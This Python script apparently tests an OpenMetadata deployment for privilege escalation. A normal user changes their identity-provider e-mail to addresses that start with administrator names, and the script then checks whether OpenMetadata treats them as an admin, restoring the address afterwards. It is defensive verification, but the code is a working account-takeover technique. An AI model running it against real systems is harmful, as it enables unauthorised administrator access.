"""Try to become an OpenMetadata administrator by changing one's own e-mail address.

OpenMetadata can take a person's name from the part of the e-mail address before the @.
If a person may change that address at the identity provider, they can pick the name of an
administrator. This logs in as an ordinary person, asks the identity provider for the form
to update the own profile, changes the address to one that starts with the administrator's
name, logs in to OpenMetadata and reports who it sees. The address is put back after each
attempt.

Runs on the host. Prints one JSON line and exits non-zero if the address changed, or if
OpenMetadata saw the person as anyone else or as an administrator.
"""

import html
import json
import os
import re
import sys
import urllib.parse

import openmetadata_login as login

# The names OpenMetadata treats as administrators, at a foreign and at the home domain.
ADDRESSES = (
    "dave@intruder.example",
    "catalog-bootstrap@intruder.example",
    "dave@example.com",
    "catalog-bootstrap@example.com",
)
FIELD = re.compile(r'<input[^>]+name="(email|firstName|lastName)"[^>]*value="([^"]*)"')


def change_address(person: str, password: str, address: str) -> str | None:
    """Change the person's address through the profile form; return the old one, if it took."""
    browser = login.new_browser()
    _, page = login.sign_in(browser, person, password, "unused" * 8, kc_action="UPDATE_PROFILE")
    action = login.FORM_ACTION.search(page)
    profile = {name: html.unescape(value) for name, value in FIELD.findall(page)}
    if not action or "email" not in profile:
        return None
    form = urllib.parse.urlencode({**profile, "email": address}).encode()
    landed, _ = login.submit(browser, html.unescape(action[1]), form)
    status = urllib.parse.parse_qs(urllib.parse.urlparse(landed).query).get("kc_action_status")
    return profile["email"] if status == ["success"] else None


def attempt(person: str, password: str, address: str) -> dict:
    own = change_address(person, password, address)
    report: dict = {"address": address, "changed": own is not None}
    if own is not None:
        try:
            seen = login.profile(person, password)
            report |= {key: seen[key] for key in ("status", "seen_as", "admin")}
        finally:
            report["restored"] = change_address(person, password, own) is not None
    return report


def main() -> int:
    person, password = sys.argv[1], os.environ["DEMO_USER_PASSWORD"]
    attempts = [attempt(person, password, address) for address in ADDRESSES]
    print(json.dumps({"person": person, "attempts": attempts}))
    return int(
        any(
            found["changed"] or found.get("admin", False) or found.get("seen_as", person) != person
            for found in attempts
        )
    )


if __name__ == "__main__":
    sys.exit(main())
